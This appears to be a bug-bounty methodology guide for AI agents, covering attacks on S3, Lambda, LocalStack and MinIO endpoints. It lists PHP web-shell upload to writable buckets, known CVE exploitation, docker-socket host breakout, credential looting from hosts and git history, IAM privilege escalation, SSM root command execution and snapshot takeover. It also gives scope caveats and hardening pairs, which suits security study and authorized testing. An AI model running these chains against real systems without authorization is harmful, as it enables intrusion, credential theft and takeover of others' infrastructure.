---
technology: "AWS-flavored attack surface (S3 / Lambda / LocalStack)"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
source: "corpus-grounded (AWS command-context gate, internal coverage ledger) + upstream-verified: LocalStack docs (edge port 4566, awslocal, permissive default auth), GHSA-hpr6-f4vq-mxch / NVD CVE-2021-32090 (LocalStack dashboard OS command injection via functionName, <0.12.10, fixed 0.12.10; Sonar source 'Hack the Stack with LocalStack'), AWS CLI docs (--endpoint-url, credential file chain, AKIA/ASIA key prefixes), MinIO docs (S3-compatible API), 2026-11-12; Supplement 2026-11-13: six2dez/pentest-book (enumeration/cloud/aws.md, no license — rewritten with attribution), accessed 2026-11-13; Supplement 2 2026-11-13: rewritten from dafthack/CloudPentestCheatsheets (cheatsheets/AWS.md), MIT, accessed 2026-11-13; Enrichment 2026-12-03: triage table, code-pairs, CVE quick table and coverage closeout added — verified against NVD/GHSA for MinIO CVE-2023-28432 (bootstrap env disclosure, CISA KEV), CVE-2024-24747, CVE-2024-55949 (IAM import privesc), CVE-2025-62506 (session-policy bypass, fixed RELEASE.2025-10-15T17-29-55Z), and LocalStack auth-token/licensing docs"
provenance: "corpus-grounded: 7 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger; 2026-12-03 enrichment consulted NVD, GitHub Security Advisories, Red Hat/Tenable CVE pages, MinIO release notes, and LocalStack documentation (sources in ## References)"
last-refresh: 2026-12-03
---

Companion page: [[aws|AWS-flavored attack surface overview]] — S3/Lambda/LocalStack in one model. Tool notes live in the tools vault; Appendix A names tools in prose.

# AWS bug bounty methodology (S3 / Lambda / LocalStack)

**Scope:** S3-API endpoints (real AWS, MinIO, LocalStack), Lambda function enumeration/code pulls, LocalStack service abuse, and AWS credential loot on hosts. **Out of scope:** cloud-console phishing/IAM-logic bugs (no endpoint to enumerate from outside), EC2 metadata SSRF as a topic (belongs to web-app SSRF units; the metadata IP appears here only as a loot location).

**Authorization:** writing to buckets and invoking Lambda mutates other people's storage and compute — list-only first, upload only into a path you can justify, and treat emulated services as production (they usually sit next to it).

## Where the money is (triage priority)

The chain almost always resolves to one of two questions — *what does this endpoint accept as auth*, and *where do the real credentials live* — so work the list top-down and stop escalating the moment a lower-effort tier pays out. Severities below are blast-radius estimates; the program's rubric wins.

| Priority | Class | Typical shape on the wire | Where | Typical severity |
|---|---|---|---|---|
| 1 | Unauth emulator / self-hosted endpoint | 4566 answers with dummy keys; MinIO `/minio/bootstrap/v1/verify` leaks `MINIO_ROOT_PASSWORD` (CVE-2023-28432) | Phase 2, CVE table | Critical |
| 2 | Credential loot → real-AWS pivot | `AKIA…` in git history / `~/.aws/credentials` / env / Lambda env | Phase 5, Supplement S2–S4 | Critical |
| 3 | S3-as-webroot → RCE | site assets load from `s3.example.com`; bucket is writeable | Phase 3B/3C | Critical |
| 4 | Lambda source → reused secret | `get-function` → `Code.Location` zip → hardcoded signing key / DB pass | Phase 4A | High–Critical |
| 5 | IAM privilege escalation with a working key | `iam:*`/`sts:AssumeRole`/`lambda:UpdateFunctionCode` grantable to self | Supplement S4–S6 | Critical |
| 6 | Emulated / real secret stores | CloudWatch logs, SecretsManager, SSM params hold automation leftovers | Phase 4B, Supplement S6/T11 | High |
| 7 | Object loot (list/sync) | world- or key-readable buckets: DB dumps, SSH keys, backups | Phase 3A | Medium–High |
| 8 | S3 subdomain / bucket takeover | dangling CNAME → `NoSuchBucket` you can re-register | Supplement S8 | Medium–High |
| 9 | MinIO IAM privesc post-cred | import-API / session-policy bypass (CVE-2024-55949, CVE-2025-62506) | CVE table | High |
| 10 | Docker-socket breakout of LocalStack | `/var/run/docker.sock` mounted into the container | Phase 4D | Critical (host RCE) |
| 11 | Snapshot / image loot | public EBS/RDS snapshots, ECR private images | Supplement S7 | Medium–High |

Tiers 1–4 are where most payouts live on a fresh target; 5–11 are the credentialed deepening once a key works. Do tier 1 (a read, no auth) before tier 3 (a write) — the no-auth read is both cheaper and lower-risk.

## Decision tree (one screen)

1. Port 4566 open (or `awslocal` present on a host) → LocalStack path (Phase 4).
2. `x-amz-*` headers / XML errors / `Server: MinIO` on any port → S3-API path (Phase 3), creds needed → Phase 5 loot order.
3. Keys found (git, env, `~/.aws/credentials`) → test against both real AWS (carefully) and the discovered endpoint via `--endpoint-url`.
4. Web app on the same host whose images/files load from an `s3.`-style subdomain → webroot-upload chain (Phase 3C).
5. `lambda list-functions` answers → Phase 3D code pulls.

## Phase 1 — Discovery and fingerprinting

```bash
nmap -sV -p- 198.51.100.10          # 4566/tcp http = LocalStack edge; odd high port + MinIO banner = S3 API
curl -sI http://s3.example.com/ | grep -i x-amz      # x-amz-version-id / x-amz-request-id => S3-shaped
ffuf -u http://example.com -H 'Host: s3.FUZZ.example.com' -w <subdomain list>   # s3./cloud. vhosts
# a /health JSON status blob or a redirect to a DynamoDB-style /shell on the vhost = LocalStack family
```

On-host (post-shell) enumeration: `~/.aws/credentials`, `~/.aws/config`, `env | grep AWS_`, `boto3.Session(... endpoint_url=...)` in app source, docker-compose files mentioning `localstack` (image tag = version), `which awslocal`, hostname (`aws`-style names are a strong tell).

**Expected outputs to recognise.** `curl -sI http://s3.example.com/` returns `x-amz-request-id` / `x-amz-id-2` headers and an XML body `<Error><Code>AccessDenied</Code>` → S3-shaped; `Server: MinIO` (and often `x-amz-bucket-region`) → self-hosted MinIO; a JSON `{"status":"running",...}` health blob on 4566 → LocalStack edge. A bare `403` with no `x-amz-*` is probably *not* S3 — re-fingerprint before aiming the CLI.

**Decision point.** 4566 open OR `awslocal` on a host → Phase 4 (no-auth path, tier 1). `x-amz-*` with real-AWS signature enforcement (keys rejected) → you need loot first (Phase 5) before Phase 3. `Server: MinIO` → try the unauth CVE-2023-28432 disclosure (CVE table) *before* hunting creds.

**Evidence to capture.** The response headers and XML/JSON body verbatim (vendor + auth posture), the port, and the subdomain that served it — this is the "what endpoint, what auth" half of every later finding.

## Phase 2 — Aim the CLI

```bash
aws configure                  # emulators: ANY dummy access key + secret pass; real AWS rejects them
aws --endpoint-url=http://s3.example.com s3 ls
aws --endpoint-url=http://127.0.0.1:4566 dynamodb list-tables      # on-box LocalStack
awslocal logs describe-log-groups                                   # awslocal = endpoint preset to 4566
```

Notes: the CLI insists on *some* credential material even against emulators — dummy values are the accepted pattern because LocalStack does not validate signatures by default (upstream-documented posture, not a bug class). Use `--profile` to keep real vs emulator contexts separate. Real-AWS context: keys with `AKIA` prefix are long-lived, `ASIA` are session tokens (check expiry before deep chains).

**Expected outputs — the auth-posture oracle.** Against an emulator, `s3 ls` with garbage keys returns a bucket list (or an empty `""` with exit 0) — *acceptance is the fingerprint*. Against real AWS, the same keys return `An error occurred (InvalidAccessKeyId) when calling the ListBuckets operation`, and a wrong secret returns `SignatureDoesNotMatch` — rejection confirms you are hitting Amazon and need genuine loot. A `403 AccessDenied` (not `InvalidAccessKeyId`) means the keys are *valid* but unprivileged — pivot to `sts get-caller-identity` (Supplement S2) to learn who you are rather than assuming the key is dead.

**Note on the 2025–2026 LocalStack change.** Newer LocalStack images require a `LOCALSTACK_AUTH_TOKEN` to *start the container* (a licensing gate, moving to a single image in 2026); this authenticates the container to LocalStack's service, not API callers. A running instance still accepts unsigned requests on 4566 — the no-auth request posture is unchanged, so dummy-key acceptance remains the tier-1 tell.

**Evidence to capture.** The exact error string (or the successful listing) proves the auth posture in one line — paste it into the finding verbatim; it is the difference between "misconfigured emulator exposed to the network" and "stolen production key."

## Phase 3 — S3-API chains

**A. Enumerate:** `s3 ls` → `s3 ls s3://<bucket>` → `s3 sync s3://<bucket> .` (keys, DB dumps, SSH keys — one corpus chain pulled an encrypted `id_ed25519` straight out of an "internal" bucket; `s3api list-objects` when you need metadata).

**B. Fingerprint webroot-served buckets:** if the site's images/files load from the bucket's paths, the bucket IS the web root — check what executes server-side (a `.php` probe that renders = PHP handler).

**C. Webroot upload → shell:** `echo '<?php system($_REQUEST["cmd"]); ?>' > sh.php` then `aws --endpoint-url=... s3 cp sh.php s3://<bucket>/` and request it on the main site (corpus-proven both against an emulated endpoint and a MinIO-fronted site). This is a DESTRUCTIVE step: get the upload justified first.

**D. Credential reuse:** object loot feeds the rest — SSH keys, app DBs, config files; MinIO creds usually come from the owning application (one corpus app leaked them through a mass-assignment escalation).

## Phase 4 — Lambda and LocalStack

**A. Lambda enumeration with keys:**

```bash
aws --endpoint-url=http://cloud.example.com lambda list-functions
aws --endpoint-url=http://cloud.example.com lambda get-function --function-name <name> | jq .Code.Location
wget -O code.zip <Code.Location> && unzip code.zip    # handler source: read for secrets
```

Corpus-proven: keys from a git commit's old version of a script → list → get-function → the handler's hardcoded secret (a JWT signing key) unlocked the main app. On emulators the same verbs work with dummy creds.

**B. LocalStack service abuse (post-shell or reachable endpoint):** CloudWatch logs hold what automation logged — `awslocal logs describe-log-groups` → `describe-log-streams --log-group-name <g>` → `get-log-events` (corpus: cloudtrail-group streams whose events named RotateSecret/RestoreSecret operations); follow to `awslocal secretsmanager list-secrets` and read values. Emulated DynamoDB: `dynamodb list-tables` → `scan --table-name users` for credential rows.

**C. LocalStack RCE era (CVE-2021-32090):** versions below 0.12.10 pass the dashboard's `/lambda/<functionName>/code` parameter unsanitized into a shell command (`get-function --function-name %s` → `subprocess` with `shell=True`; upstream Sonar write-up). Image tags in compose files date the instance. DESTRUCTIVE: command injection on a shared dev stack.

**D. Container posture:** compose files frequently map the host docker socket into the LocalStack container (needed for the lambda executor); code execution inside it is one `docker` invocation from the host — check `DOCKER_HOST`, `/var/run/docker.sock` mounts, and the `LAMBDA_EXECUTOR` environment before claiming impact.

## Phase 5 — Credential loot order (on-host)

1. `~/.aws/credentials` and `~/.aws/config` (profiles = environments; note endpoints configured there — the file itself redirects the CLI).
2. `env` — `AWS_ACCESS_KEY_ID` / `AWS_SECRET_ACCESS_KEY` / session tokens.
3. Application source: `boto3.Session(aws_access_key_id=..., endpoint_url=...)`.
4. Git history: the masked `<aws_access_key_id>` in current source appears in cleartext in earlier commits (corpus-proven; also check deleted config scripts).
5. Metadata endpoint at 169.254.169.254 where an SSRF already exists (separate unit's primitive; here only as a loot location).

## Phase 6 — Defense and validation notes

- **Finding shape:** endpoint + auth posture evidence (dummy-key acceptance), enumerated object/function lists (names, counts as *your* log, not the report's), the read/upload artifact, and blast radius (which web root, whose secrets).
- **Defender telemetry to note and avoid:** SigV4 failures from unknown IPs against real buckets; LocalStack access from outside the dev subnet; bucket-object creation events on web-serving prefixes.
- **Hardening for the report:** never expose LocalStack unauthenticated (network-restrict it; it is a dev tool with intentionally absent auth); upgrade past 0.12.10; keep the docker socket out of it where possible; bucket policies that separate webroot prefixes from upload paths; rotate any key found in git history — commits are forever.

## Code-level failure modes (VULNERABLE / SECURE)

The "code" that fails in this unit is policy JSON, Lambda handlers, and compose YAML. Each pair below is the root cause behind a technique above — cite the SECURE form in the remediation paragraph of the matching finding.

**A. S3 bucket policy — public write is webroot RCE (Phase 3C).** A `Principal: "*"` with `s3:PutObject` on a bucket that also serves the site turns object storage into the document root.

```json
// VULNERABLE — anyone can write objects the web tier will serve
{ "Effect": "Allow", "Principal": "*",
  "Action": ["s3:GetObject", "s3:PutObject"],
  "Resource": "arn:aws:s3:::assets.example.com/*" }

// SECURE — public READ only, writes require an authenticated principal,
// and uploads land in a prefix the web tier never executes
{ "Effect": "Allow", "Principal": "*",
  "Action": "s3:GetObject",
  "Resource": "arn:aws:s3:::assets.example.com/public/*" }
```
Test: `aws --endpoint-url=… s3 cp probe.txt s3://<bucket>/` — a 200 on write to a web-served prefix is the finding; do not escalate to a shell upload until the write is justified in scope.

**B. IAM policy — wildcards are a privesc grant (Supplement S4).** An identity that can rewrite its own authority needs only one of these actions; the wildcard hands over all of them.

```json
// VULNERABLE — self-service administrator
{ "Effect": "Allow", "Action": "iam:*", "Resource": "*" }

// SECURE — scoped verbs, explicit resources, no iam:Attach*/Put*/Create*Policy on self
{ "Effect": "Allow",
  "Action": ["s3:GetObject", "logs:GetLogEvents"],
  "Resource": ["arn:aws:s3:::reports.example.com/*",
               "arn:aws:logs:eu-west-1:ACCOUNT:log-group:/app/*:*"] }
```
Test: the Supplement S3 policy-dump loop; grep the result for `"Action": "*"`, `iam:`, `sts:AssumeRole`, and `lambda:UpdateFunctionCode`. One match held by your identity is a documented escalation path — report the path, not the policy dump.

**C. Lambda handler — hardcoded secret reused elsewhere (Phase 4A).** Function source pulled via `Code.Location` routinely holds the key that unlocks the main app.

```python
# VULNERABLE — signing key baked into the handler, readable by anyone who can get-function
JWT_SECRET = "s3cr3t-signing-key"        # same key the web app verifies with
def handler(event, _ctx):
    return {"token": jwt.encode(event["claims"], JWT_SECRET, algorithm="HS256")}

# SECURE — pulled from SecretsManager/SSM at runtime, scoped to the function role,
# rotated, and never in the deployment zip
def handler(event, _ctx):
    secret = boto3.client("secretsmanager").get_secret_value(SecretId="jwt-signing")["SecretString"]
    return {"token": jwt.encode(event["claims"], secret, algorithm="HS256")}
```
Test: `unzip` the pulled zip and grep for `SECRET`, `KEY`, `password`, `token`, `AKIA`. A live reusable secret is the finding — demonstrate reuse against one request, not a credential-stuffing run.

**D. LocalStack compose — the host docker socket is a breakout (Phase 4D).** The lambda executor needs Docker, so teams mount the host socket; code execution inside the container is then one `docker run -v /:/host` from owning the host.

```yaml
# VULNERABLE — host socket + arbitrary mounts into a network-reachable emulator
services:
  localstack:
    ports: ["0.0.0.0:4566:4566"]                 # exposed off-loopback
    volumes: ["/var/run/docker.sock:/var/run/docker.sock"]

# SECURE — loopback-only bind, socket proxy with a deny-by-default ruleset,
# and the emulator on an isolated dev network
services:
  localstack:
    ports: ["127.0.0.1:4566:4566"]
    environment: ["DOCKER_HOST=tcp://socket-proxy:2375"]
    networks: ["dev-internal"]
```
Check `DOCKER_HOST`, `/var/run/docker.sock` mounts, and `LAMBDA_EXECUTOR` before claiming host impact — a proxied or absent socket breaks the chain.

## Noise and scope discipline (what NOT to do at volume)

Cloud endpoints log every call, and the loud ones end engagements. Keep to single-request, evidence-first testing:

- **No bucket-name brute-force floods at scale.** `cloud_enum`/`S3Scanner` against a wordlist of thousands of permutations is noisy and routinely out of scope — enumerate names you can *derive* from the target (observed subdomains, asset URLs, Route 53 records per Supplement T6) first, and keep permutation lists small and target-specific.
- **List before you sync, sync a sample before a mirror.** `s3 ls s3://<bucket>` and `s3api list-objects --max-items 20` establish the finding; a full `s3 sync` of a multi-GB bucket is exfiltration you have to justify and clean up. Pull the one object that proves impact (a single config file, a single key), not the whole bucket.
- **Never invoke, write, or mutate for "confirmation" on real AWS without explicit gating.** `lambda invoke`, `s3 cp` (write), `s3 rm`, `iam attach-user-policy`, `ec2 modify-instance-attribute`, `rds modify-db-instance`, `ssm send-command`, `secretsmanager put-secret-value` are all state-changing or billable — a successful *read* enumeration (`get-function`, `list-secrets`, `describe-*`) usually proves the finding without touching state.
- **Run honeytoken detection before you burn a key.** `pacu` `run iam__detect_honeytokens` FIRST (Supplement T13): canary `AKIA` keys are seeded precisely to flag an attacker's first `sts get-caller-identity` — triggering one tells the defender and often voids the engagement.
- **No internal port-scanning off the metadata/SSRF primitive.** The 169.254.169.254 loot location (Phase 5.5) is a single targeted read, not a pivot to scanning the VPC.
- **CVE-2023-28432 and the CVE-2021-32090 injection are destructive/disclosive by nature** — one proof request, captured, then stop; do not loop the Metasploit/Nuclei module across a range of hosts.

Volume discipline is also opsec: `cloudtrail describe-trails` (Supplement T12) tells you where your calls are shipping before you make the loud ones.

## Verified CVE quick table

Weighted to live techniques and current-year advisories; verify the exact fixed release against the linked advisory before asserting a version in a report (MinIO pins by `RELEASE.<timestamp>`, not semver). Pre-2024 rows are one-line context for chains still seen in the field.

| Component | CVE | Technique it enables | Fixed |
|---|---|---|---|
| MinIO (distributed) | CVE-2023-28432 | Unauth POST `/minio/bootstrap/v1/verify` dumps env incl. `MINIO_ROOT_PASSWORD`/`MINIO_SECRET_KEY` → instant admin creds; CISA KEV, Metasploit + Nuclei exist | `RELEASE.2023-03-20T20-16-18Z` |
| MinIO | CVE-2024-24747 | Access key silently inherits its parent key's admin permissions (privesc) | `RELEASE.2024-01-31T20-20-33Z` |
| MinIO | CVE-2024-55949 | Privilege escalation via the IAM import API (CWE-269, affects all users) — post-credential account takeover | fixed 2024 release (per advisory) |
| MinIO | CVE-2025-62506 | Service/STS accounts with restricted **session policies** bypass those inline restrictions (CVSS 8.1) — escalate a scoped key | `RELEASE.2025-10-15T17-29-55Z` |
| LocalStack (dashboard era) | CVE-2021-32090 | `<0.12.10`: `/lambda/<functionName>/code` → unsanitized param into `subprocess(shell=True)` RCE; image tag in compose dates the instance | `0.12.10` |

Reading this table: a `Server: MinIO` banner makes CVE-2023-28432 the *first* probe (unauth, hands you root creds), ahead of any credential hunt. Once you hold a MinIO service/STS key, CVE-2024-55949 / CVE-2025-62506 turn a scoped key into an admin one — check the deployed `RELEASE` string (the MinIO Console footer or `mc admin info`), not the docs. The LocalStack injection is dated by the compose image tag; absence of the dashboard in modern single-image builds retires it.

## Coverage closeout — falsifiable claims

Frame "done" as claims you tried to *disprove* and could not — a defended claim is evidence; a ticked box is not. For each, record the method, the request, and the result, and name the boundary you did not cross so any residual-risk line stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An S3/Lambda endpoint accepts unauthenticated or dummy-key requests | real-AWS rejects garbage keys (`InvalidAccessKeyId`/`SignatureDoesNotMatch`) on every reachable endpoint; no 4566/MinIO answers unsigned |
| A web-served bucket accepts writes to an executable prefix | every `PutObject` to a web-root prefix is denied; writes land only in a non-executing path (code-pair A) |
| A discoverable credential reaches real AWS | every key found (git history, env, `~/.aws`, Lambda env) is dead or scoped to nothing — `sts get-caller-identity` fails or returns no useful grant |
| A held key can escalate its own authority | the S4 verb list and `iam__privesc_scan` find no grantable `iam:`/`sts:AssumeRole`/`lambda:UpdateFunctionCode` path |
| An emulated/real secret store leaks automation secrets | CloudWatch logs, SecretsManager, SSM params return nothing sensitive to the identity you hold |
| A MinIO deployment discloses or escalates by version | the deployed `RELEASE` post-dates CVE-2023-28432/24747/55949/62506 and `/minio/bootstrap/v1/verify` returns no env |
| A dangling DNS record allows bucket/subdomain takeover | every CNAME target resolves to a live, owned bucket — no `NoSuchBucket` you could re-register (Supplement S8) |
| The LocalStack container is a host-breakout | no host `docker.sock` mount, or it is proxied/deny-listed; `LAMBDA_EXECUTOR` does not reach the host |

The claims you can rarely close from outside: whether a *stopped* instance's user-data or a snapshot you cannot see holds loot, and whether an endpoint that rejects your keys is still exposed to a better-positioned attacker. Name those as residual risk tied to credentials/position you lacked, not as proven-secure.

## Appendix A — Tooling (named in prose)

- **aws CLI (v2)** — everything above; `--endpoint-url` and `--profile` are the two flags that matter.
- **awslocal** — LocalStack's endpoint-preset wrapper, present on hosts that use the emulator.
- **boto3** — the SDK form of the same calls in application source (loot and tooling).
- **nmap / ffuf / curl** — endpoint and vhost discovery; header triage for x-amz markers.
- **jq / unzip / wget** — Code.Location handling and secret extraction from pulled source.
- References (upstream-verified for this page): LocalStack documentation; GHSA/NVD CVE-2021-32090 with Sonar's source-level write-up; AWS CLI credential-provider docs; MinIO S3-API compatibility docs.

## Appendix B — Quick reference

```bash
aws configure                                            # dummy keys for emulators
aws --endpoint-url=http://s3.example.com s3 ls
aws --endpoint-url=http://s3.example.com s3 sync s3://<bucket> .
aws --endpoint-url=http://cloud.example.com lambda list-functions
aws --endpoint-url=http://cloud.example.com lambda get-function --function-name <name>   # -> Code.Location
awslocal logs describe-log-groups                        # LocalStack on-box
awslocal secretsmanager list-secrets
```

## Supplement (2026-11-13) — real-AWS chains once keys work

Rewritten from six2dez/pentest-book (`enumeration/cloud/aws.md`, no license — rewritten with attribution), accessed 2026-11-13. Facts re-verified at write time: key prefixes and privesc actions against AWS's IAM identifiers documentation and the RhinoSecurity-derived IAM privilege-escalation research mirrored on hackingthe.cloud; no CVEs involved. The page's out-of-scope line excluded *outside-in* IAM logic — with a working key the IAM surface is CLI-enumerable and belongs here.

**S1. Classify the key before anything else.** The access-key prefix names the object you stole (AWS-documented "unique ID prefixes"): `AKIA` long-lived access key, `ASIA` temporary STS access key (unique only with its secret + session token — useless without the token), `ABIA` STS bearer token, `ACCA` context-specific credential, `AGPA` group, `AIDA` IAM user, `AIPA` EC2 instance profile, `ANPA`/`ANVA` managed policy / policy version, `APKA` public key, `AROA` role, `ASCA` certificate. An `AIPA…` string in a config file is an instance-profile reference, not a key.

**S2. Identity and account, one call each:**

```bash
aws sts get-caller-identity                       # exactly who the key is; always safe
aws sts get-access-key-info --access-key-id AKIA… # the owning account ID
```

**S3. Map effective permissions.** Enumerate every policy attached to the identity, then resolve each to its default version document; the loop below lands the full Action/Resource grid in one log (inline policies come from `list-user-policies`/`get-user-policy`, group and role variants follow the same shape):

```bash
for arn in $(aws iam list-policies --query 'Policies[].Arn' --output text); do
  aws iam get-policy-version --policy-arn "$arn" --version-id \
    $(aws iam get-policy --policy-arn "$arn" --query 'Policy.DefaultVersionId' --output text)
done | tee policies.log      # grep for '"Action": "*"' and '"Resource": "*"'
```

Automated equivalents, named in prose: enumerate-iam brute-forces API calls to derive working permissions; PMapper builds the privilege graph and finds escalation paths; ScoutSuite and Cloudsplaining audit from collected credentials; aws_consoler converts a keyset into a console URL when console access is the goal.

**S4. The privilege-escalation verb list** (each action, held alone, is a documented path — verify the full current set against the RhinoSecurity/hackingthe.cloud table): `iam:CreateLoginProfile`/`iam:UpdateLoginProfile` (set a console password on a privileged user), `iam:AddUserToGroup` (self-add to an admin group), `iam:CreateAccessKey` (mint keys for a privileged user), `iam:AttachUserPolicy` (bolt AdministratorAccess onto yourself), `iam:UpdateAssumeRolePolicy` (rewrite a role's trust to admit you), `lambda:UpdateFunctionCode` / `lambda:UpdateFunctionConfiguration` (poison function code or add a malicious layer, inherit the role at next invoke), `glue:UpdateDevEndpoint` (swap the SSH key on a dev endpoint whose role you then inherit).

**S5. EC2 pivots with the right verbs.** `ec2:ModifyInstanceAttribute` lets you replace user-data on a *stopped* instance; a multipart MIME with `cloud_final_modules: [[scripts-user, always]]` plus a shell script runs as root at next boot. The quieter chain is role stapling: `iam:CreateInstanceProfile` → `iam:AddRoleToInstanceProfile` → `ec2:AssociateIamInstanceProfile` on an instance you can reach — the target now serves the new role's credentials on its metadata endpoint.

**S6. SSM as RCE-by-API.** Where `ssm:SendCommand` is allowed and the agent is installed (check `ssm describe-instance-information`), `AWS-RunShellScript` executes as root on the instance and `ssm list-command-invocations --details` returns output — no exploit needed. `ssm describe-parameters` / `ssm get-parameters` is the secrets store on the same service; walk it the same way as SecretsManager (`secretsmanager get-secret-value --secret-id <name>`).

**S7. Other people's snapshots.** Public EBS snapshots are searchable by account or keyword (`ec2 describe-snapshots --restorable-by-user-ids all`); turn a hit into a volume in your own account (`ec2 create-volume --snapshot-id …`), attach it, mount, and grep. RDS public snapshots follow the same arc with a twist: restore the snapshot (`rds restore-db-instance-from-db-snapshot`), then `rds modify-db-instance --master-user-password` — you now own the database's master login. ECR rounds it out: `ecr get-login-password | docker login` then pull and inspect the private images.

**S8. S3 bucket takeover.** A dangling subdomain CNAME pointing at a `*.s3.amazonaws.com` name that no longer exists (404 `NoSuchBucket`) can be re-registered by anyone — create the bucket in the matching region and you control what the subdomain serves. Same energy, other direction: a *writeable* bucket that a webapp loads scripts from is stored XSS against every visitor. Recon tooling for the bucket hunt, named in prose: cloud_enum, lazys3, S3Scanner, and the grayhatwarfare public-bucket search index.

## Supplement 2 (2026-11-13) — credentialed enumeration breadth (dafthack rewrite)

Rewritten from dafthack/CloudPentestCheatsheets (`cheatsheets/AWS.md`), MIT, accessed 2026-11-13. Verified at write time: pacu commands against the RhinoSecurityLabs README and wiki (pip/pipx install — the cheat's `sudo bash install.sh` is gone from the current README), Access Analyzer verbs against the AWS CLI reference, cloudfox/prowler invocations against their own docs. Two source items deliberately not carried: the IMDS section (this unit's scope line puts metadata-SSRF mechanics in the web-app units — the metadata IP stays a loot location only) and WeirdAAL (repo dormant for years; pacu covers the same ground and is maintained).

**T1. AWS is regional — enumerate in loops.** Every verb takes `--region` and answers with only that region's view. Keep a `regions.txt` and wrap enumeration in `while read r; do ... --region $r; done < regions.txt`, adding `--profile $p` plus an outer accounts loop for multi-account estates. Validate each profile first: `sts get-caller-identity` inside the same loop.

**T2. Sweep the principals, then the trust.** `iam list-users` / `iam list-roles` name every principal; export the role ARNs and attempt `sts assume-role --role-arn <arn> --role-session-name <name>` on each. Every success is a role whose trust policy admits you, your account, or a wildcard — and assumed-role credentials inherit that role's permissions. Failures are low-noise; successes surface as ordinary AssumeRole events, easy to lose among automation.

**T3. Read the defender's own homework.** IAM Access Analyzer analyzers hold pre-computed exposure findings: `accessanalyzer list-analyzers` → `list-findings --analyzer-arn <arn>` → `get-finding --analyzer-arn <arn> --id <id>` enumerates the account's external and public access (cross-account buckets, public roles, unused access) exactly as fast as the org could audit it.

**T4. EC2 user data, read side.** S5 covers writing user data for boot-time execution; the read side is pure loot: `ec2 describe-instance-attribute --instance-id <id> --attribute userData --query 'UserData.Value'` returns base64 — decode for boot scripts and their embedded keys, looped across regions and accounts. [[azure]] documents the same idea for Azure VM user data.

**T5. Credentialed external-surface inventory.** One regions loop collects what faces the internet: `ec2 describe-instances --query 'Reservations[].Instances[].PublicIpAddress'`, `elbv2 describe-load-balancers --query 'LoadBalancers[*].DNSName'` (plus classic `elb describe-load-balancers`), `rds describe-db-instances --query 'DBInstances[*].[Endpoint.Address,PubliclyAccessible]'`, `eks describe-cluster --name <c> --query 'cluster.resourcesVpcConfig.publicAccessCidrs'` and the cluster endpoint, `directconnect describe-connections` for the dedicated links, `ec2 describe-security-groups` / `describe-subnets` for topology. arkadiyt's aws_public_ips automates the crawl (driven by `AWS_PROFILE`/`AWS_REGION` per iteration); CloudFox's endpoints command merges the same inventory with IAM analysis.

**T6. Route 53 is the DNS source of truth.** `route53 list-hosted-zones` → `list-resource-record-sets --hosted-zone-id <id>` — the complete subdomain map including internal-only zones, and the CNAME targets that feed S8's dangling-record takeover checks.

**T7. API Gateway inventory.** `apigateway get-rest-apis` (REST APIs) and `apigatewayv2 get-apis` (HTTP/WebSocket) — each carries stages and an `execute-api` endpoint that may front internal logic; pull stage details (`get-stages`) before probing invoke URLs.

**T8. EKS lands you a kubeconfig.** `eks list-clusters` → `eks update-kubeconfig --name <cluster> --region <region>` writes cluster credentials into `~/.kube/config` — the same get-credentials pivot documented in [[gcp]]. What it actually grants depends on the cluster's access mapping; enumerate with `kubectl` before claiming impact ([[kubernetes]]).

**T9. ECS task definitions hold plaintext env vars.** `ecs list-task-definitions` → `ecs describe-task-definition --task-definition <arn> --query 'taskDefinition.containerDefinitions[].environment'` — the same secret class as Lambda environment variables, in the orchestration layer nobody audits.

**T10. CloudFormation is a secrets and roles index.** `cloudformation describe-stacks` pays twice: `Stacks[].Parameters` / `Outputs` routinely carry passwords, keys, and internal endpoints; `.RoleARN` names the IAM role each stack executes as — a ready-made target list for pass-role-style abuse.

**T11. KMS walk.** `kms list-keys` / `list-aliases` → `describe-key` for the policy → `kms decrypt --ciphertext-blob fileb://<loot>` unseals what the estate sealed with its own keys (the [[gcp]] KMS-decrypt counterpart). Same secret-store family: SecretsManager and SSM are S6, and CloudWatch log groups (`logs describe-log-groups` → `get-log-events`) hold the same class of automation leftovers on real AWS as on the Phase 4B emulators.

**T12. Check the trail before getting loud.** `cloudtrail describe-trails` shows where logs ship and whether a multi-region trail exists — an opsec input, not a bypass.

**T13. Pacu as the framework.** Rhino Security's pacu wraps this whole supplement: `set_keys` (or `import_keys <profile>` to pull straight from `~/.aws/credentials`), `run iam__detect_honeytokens` FIRST — canary keys flag the account before you burn it — then `run iam__enum_permissions` / `whoami`, and `run iam__privesc_scan` to run the S4 verb list against the actual policy set. Its session database caches results to minimize API calls and their CloudTrail entries. Fleet-wide audits per profile: ScoutSuite (`scout aws`), prowler (`prowler aws --profile <p>`), CloudFox (`cloudfox aws -p <p> all-checks`).

## References

Verification trail for the enrichment claims (version gates, flag semantics, advisory details). Corpus field-knowledge is attributed inline above; the URLs below are the primary sources consulted during enrichment.

- NVD, CVE-2023-28432 (MinIO bootstrap env disclosure) — https://nvd.nist.gov/vuln/detail/CVE-2023-28432
- CISA Known Exploited Vulnerabilities (CVE-2023-28432 listed) — https://www.cisa.gov/known-exploited-vulnerabilities-catalog
- Rapid7, MinIO bootstrap verify info-disclosure module (endpoint + behaviour) — https://www.rapid7.com/db/modules/auxiliary/gather/minio_bootstrap_verify_info_disc
- NVD, CVE-2024-24747 (MinIO access-key permission inheritance) — https://nvd.nist.gov/vuln/detail/CVE-2024-24747
- NVD, CVE-2024-55949 (MinIO IAM import API privilege escalation) — https://nvd.nist.gov/vuln/detail/CVE-2024-55949
- Red Hat Bugzilla 2332681 (CVE-2024-55949 analysis) — https://bugzilla.redhat.com/show_bug.cgi?id=2332681
- NVD, CVE-2025-62506 (MinIO session-policy restriction bypass) — https://nvd.nist.gov/vuln/detail/CVE-2025-62506
- Tenable, CVE-2025-62506 (fixed RELEASE.2025-10-15T17-29-55Z) — https://www.tenable.com/cve/CVE-2025-62506
- MinIO advisories index (release pinning) — https://advisories.gitlab.com/pkg/golang/github.com/minio/minio/
- NVD, CVE-2021-32090 (LocalStack dashboard command injection, <0.12.10) — https://nvd.nist.gov/vuln/detail/CVE-2021-32090
- LocalStack docs — Auth Token (container licensing gate, single-image transition) — https://docs.localstack.cloud/getting-started/auth-token/
- LocalStack blog — single-image / auth-token transition — https://blog.localstack.cloud/localstack-single-image-next-steps/
